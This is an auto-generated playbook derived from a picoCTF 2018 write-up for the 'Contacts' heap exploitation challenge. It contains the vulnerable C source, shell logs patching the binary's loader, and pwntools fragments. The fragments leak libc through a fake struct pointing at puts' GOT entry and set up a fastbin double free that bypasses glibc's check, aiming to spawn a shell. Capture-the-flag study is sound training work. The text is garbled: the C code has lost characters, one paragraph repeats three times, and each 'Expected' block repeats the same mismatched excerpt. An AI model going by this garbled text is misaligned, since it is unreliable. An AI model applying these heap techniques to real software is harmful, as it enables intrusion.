# Contacts

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CBD05B96C097DBFC`
> Repository: Dvd848/CTFs
> Original path: 2018_picoCTF/Contacts.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_picoCTF/Contacts.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** picoCTF
**Difficulty:** 

## Description

This program for storing your contacts is currently in beta. Can you hijack control and get a shell? Two binary files were attached as well: The executable and libc.so.6.

## Concept

This program for storing your contacts is currently in beta. Can you hijack control and get a shell? Two binary files were attached as well: The executable and libc.so.6.

## Objective

Reproduce the documented solution for Contacts and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Description:
- Solution:
- Solution: (command 2)
- Solution: (command 3)

## Tools

python, pwntools, gdb, file

## Phases

### analysis: Description:

This program for storing your contacts is currently in beta. Can you hijack control and get a shell? Two binary files were attached as well: The executable and libc.so.6.

```c
#include 
#include 
#include 

#define MAX_CONTACTS 16

struct contact {
    char *name;
    char *bio;
};

struct contact *contacts[MAX_CONTACTS];
unsigned int num_contacts = 0;

void print_contacts(){
    for (int i = 0; i bio != NULL){
            printf("%s - %s\n", contacts[i]->name, contacts[i]->bio);
        }else{
            printf("%s - (No bio)\n", contacts[i]->name);
        }
    }
}

struct contact *find_contact(char *name){
    for (int i = 0; i name)){
            return contacts[i];
        }
    }
    return NULL;
}

void create_contact(char *name){
    if (num_contacts == MAX_CONTACTS){
        puts("Too many contacts! Delete one first!");
        return;
    }

    struct contact *contact = (struct contact *)malloc(sizeof(struct contact));
    if (contact == NULL){
        puts("Could not allocate new contact.");
        exit(-1);
    };

    /* make a copy of the name on the heap */
    contact->name = strdup(name);
    if (contact->name == NULL){
        puts("Could not duplicate name.");
        exit(-1);
    }

    contacts[num_contacts++] = contact;
}

void delete_contact(struct contact *contact){
    free(contact->name);

    /* if the bio is set, free it as well */
    if (contact->bio != NULL){
        free(contact->bio);
    }

    free(contact);

    /* replace the corresponding index with the last contact and decrement num_contacts */
    for (int i = 0; i bio != NULL){
        free(contact->bio);
    }

    puts("How long will the bio be?");
    if (fgets(input, 4, stdin) == NULL){
        puts("Couldn't read length.");
        return;
    };

    length = strtoul(input, NULL, 10);
    if (length > 255){
        puts("Bio must be at most 255 characters.");
        return;
    }

    contact->bio = (char *)malloc(length+1);
    if (contact->bio == NULL){
        puts("Couldn't allocate bio.");
        exit(-1);
    }

    puts("Enter your new bio:");
    if (fgets(contact->bio, length+1, stdin) == NULL){
        puts("Couldn't read bio.");
        return;
    }

    puts("Bio recorded.");
}

void menu(){
    puts("Available commands:");
    puts("\tdisplay - display the contacts");
    puts("\tcreate [name] - create a new contact");
    puts("\tdelete [name] - delete an existing contact");
    puts("\tbio [name] - set the bio for an existing contact");
    puts("\tquit - exit the program");
}

int process_cmd(char *cmd){
    struct contact *contact;
    char *name;

    if (!strncmp(cmd, "display", 7)){
        print_contacts();

    }else if (!strncmp(cmd, "create", 6)){
        name = strtok(&cmd[7], "\n");
        if (name == NULL){
            puts("Invalid command");
            return 0;
        }

        create_contact(name);
        printf("Created contact \"%s\"\n", name);

    }else if (!strncmp(cmd, "delete", 6)){
        name = strtok(&cmd[7], "\n");
        if (name == NULL){
            puts("Invalid command");
            return 0;
        }

        contact = find_contact(name);
        if (contact == NULL){
            puts("Can't find contact");
            return 0;
        }

        delete_contact(contact);
        printf("Deleted contact \"%s\"\n", name);

    }else if (!strncmp(cmd, "bio", 3)){
        name = strtok(&cmd[4], "\n");
        if (name == NULL){
            puts("Invalid command");
            return 0;
        }

        contact = find_contact(name);
        if (contact == NULL){
            puts("Can't find contact");
            return 0;
        }

        set_bio(contact);

    }else if (!strncmp(cmd, "quit", 4)){
        return 1;
    }else{
        puts("Invalid option");
        menu();
    }
    return 0;
}

void command_loop(){
    char buf[512];

    menu();
    while(1){
        puts("\nEnter your command:");
        putchar('>'); putchar(' ');

        if(fgets(buf, 512, stdin) == NULL)
            break;

        if (process_cmd(buf)){
            return;
        }
    }
}

int main(int argc, char **argv){
    /* Don't buffer stdout. */
    setbuf(stdout, NULL);

    command_loop();
}
```

### exploitation: Solution:

The program provides a simple contact-management application. We will exploit the application in two stages: 1. Leak a libc address, allowing us to calculate the libc base address 2. Override a function pointer with a magic gadget, and use it to spawn a shell But first, we have to run the program. Calling it locally provides the following output: We will need to make sure it uses the supplied libc when running locally (e.g. by placing both files in the same directory). Note: I also had to modify

```bash
root@kali:/media/sf_CTFs/pico/Contacts# scp user@2018shell2.picoctf.com:/lib64/ld-linux-x86-64.so.2 .
<REDACTED_FLAG>
ld-linux-x86-64.so.2                   100%  159KB  90.1KB/s   00:01
root@kali:/media/sf_CTFs/pico/Contacts# cp contacts contacts_test
root@kali:/media/sf_CTFs/pico/Contacts# ldd contacts
        linux-vdso.so.1 (0x00007ffef2978000)
        libc.so.6 => ./libc.so.6 (0x00007ff4153f7000)
        /lib64/ld-linux-x86-64.so.2 (0x00007ff4157c3000)
root@kali:/media/sf_CTFs/pico/Contacts# ./contacts_test
Segmentation fault
root@kali:/media/sf_CTFs/pico/Contacts# patchelf  --set-interpreter ./ld-linux-x86-64.so.2 ./contacts_test
root@kali:/media/sf_CTFs/pico/Contacts# ldd contacts_test
        linux-vdso.so.1 (0x00007fffb8ffe000)
        libc.so.6 => ./libc.so.6 (0x00007f125c382000)
        ./ld-linux-x86-64.so.2 => /lib64/ld-linux-x86-64.so.2 (0x00007f125c74e000)
root@kali:/media/sf_CTFs/pico/Contacts# ./contacts_test
Available commands:
        display - display the contacts
        create [name] - create a new contact
        delete [name] - delete an existing contact
        bio [name] - set the bio for an existing contact
        quit - exit the program

Enter your command:
```

**Expected:** root@kali:/media/sf_CTFs/pico/Contacts# ./contacts
Segmentation fault
...
struct contact {
    char *name;
    char *bio;
};

[...]

void create_contact(char *name){
    if (num_contacts == MAX_CONTACTS){
        puts("Too many contacts! Delete one first!");
        return;
    }

    struct contact *contact = (struct contact *)malloc(sizeof(struct contact));
    if (contact == NULL){
        puts("Could not allocate new contact.");
        exit(-1);
    };

    /* make a copy of the name on the heap */
    contact->name = strdup(name);
    if (contact->name == NULL){
        puts("Could not duplicate name.");
        exit(-1);
    }

    contacts[num_contacts++] = contact;
}
...
void set_bio(struct contact *contact){
    [...]

    /* we'll replace the old bio */
    if (contact->bio != NULL){
        free(contact->bio);
    }

    puts("How long will the bio be?");
    if (fgets(input, 4, stdin) == NULL){
        puts("Couldn't read length.");
        return;
    };

    length = strtoul(input, NULL, 10);
    if (length > 255){
        puts("Bio must be at most 255 characters.");
        return;
    }

    [...]
...
root@kali:/media/sf_CTFs/pico/Contacts# python exploit.py
[*] '/

### exploitation: Solution: (command 2)

The program provides a simple contact-management application. We will exploit the application in two stages: 1. Leak a libc address, allowing us to calculate the libc base address 2. Override a function pointer with a magic gadget, and use it to spawn a shell But first, we have to run the program. Calling it locally provides the following output: We will need to make sure it uses the supplied libc when running locally (e.g. by placing both files in the same directory). Note: I also had to modify

```python
class Contact(c_struct):
    _fields_ = [('p_name', c_int64),
                ('p_bio', c_int64)]

#Create a fake bio which is crafted to look like a contact struct
bio_as_contact = Contact()
bio_as_contact.p_name = 0;
bio_as_contact.p_bio = e.got["puts"]

create_contact("Leak1")
set_bio("Leak1", bio_as_contact.to_bytes())
free_bio("Leak1")
create_contact("Leak2") # Heap manager will allocate fake bio as Leak2 contact struct
puts_address = u64(get_bio("Leak2").ljust(8, '\x00'))
log.info("Runtime address of puts(): {}".format(hex(puts_address)))
libc_base = puts_address - libc.symbols['puts']
log.info("LibC base: {}".format(hex(libc_base)))
assert (libc_base & 0xFFF == 0)
```

**Expected:** root@kali:/media/sf_CTFs/pico/Contacts# ./contacts
Segmentation fault
...
struct contact {
    char *name;
    char *bio;
};

[...]

void create_contact(char *name){
    if (num_contacts == MAX_CONTACTS){
        puts("Too many contacts! Delete one first!");
        return;
    }

    struct contact *contact = (struct contact *)malloc(sizeof(struct contact));
    if (contact == NULL){
        puts("Could not allocate new contact.");
        exit(-1);
    };

    /* make a copy of the name on the heap */
    contact->name = strdup(name);
    if (contact->name == NULL){
        puts("Could not duplicate name.");
        exit(-1);
    }

    contacts[num_contacts++] = contact;
}
...
void set_bio(struct contact *contact){
    [...]

    /* we'll replace the old bio */
    if (contact->bio != NULL){
        free(contact->bio);
    }

    puts("How long will the bio be?");
    if (fgets(input, 4, stdin) == NULL){
        puts("Couldn't read length.");
        return;
    };

    length = strtoul(input, NULL, 10);
    if (length > 255){
        puts("Bio must be at most 255 characters.");
        return;
    }

    [...]
...
root@kali:/media/sf_CTFs/pico/Contacts# python exploit.py
[*] '/

### exploitation: Solution: (command 3)

The program provides a simple contact-management application. We will exploit the application in two stages: 1. Leak a libc address, allowing us to calculate the libc base address 2. Override a function pointer with a magic gadget, and use it to spawn a shell But first, we have to run the program. Calling it locally provides the following output: We will need to make sure it uses the supplied libc when running locally (e.g. by placing both files in the same directory). Note: I also had to modify

```python
set_bio("FBMem1", cyclic(user_alloc_size)) 
set_bio("FBMem2", cyclic(user_alloc_size))

free_bio("FBMem1")
free_bio("FBMem2") # To bypass "double free or corruption (fasttop)" check
free_bio("FBMem1")
```

**Expected:** root@kali:/media/sf_CTFs/pico/Contacts# ./contacts
Segmentation fault
...
struct contact {
    char *name;
    char *bio;
};

[...]

void create_contact(char *name){
    if (num_contacts == MAX_CONTACTS){
        puts("Too many contacts! Delete one first!");
        return;
    }

    struct contact *contact = (struct contact *)malloc(sizeof(struct contact));
    if (contact == NULL){
        puts("Could not allocate new contact.");
        exit(-1);
    };

    /* make a copy of the name on the heap */
    contact->name = strdup(name);
    if (contact->name == NULL){
        puts("Could not duplicate name.");
        exit(-1);
    }

    contacts[num_contacts++] = contact;
}
...
void set_bio(struct contact *contact){
    [...]

    /* we'll replace the old bio */
    if (contact->bio != NULL){
        free(contact->bio);
    }

    puts("How long will the bio be?");
    if (fgets(input, 4, stdin) == NULL){
        puts("Couldn't read length.");
        return;
    };

    length = strtoul(input, NULL, 10);
    if (length > 255){
        puts("Bio must be at most 255 characters.");
        return;
    }

    [...]
...
root@kali:/media/sf_CTFs/pico/Contacts# python exploit.py
[*] '/

## Source

- Repository: `Dvd848/CTFs`
- Path: `2018_picoCTF/Contacts.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_picoCTF/Contacts.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
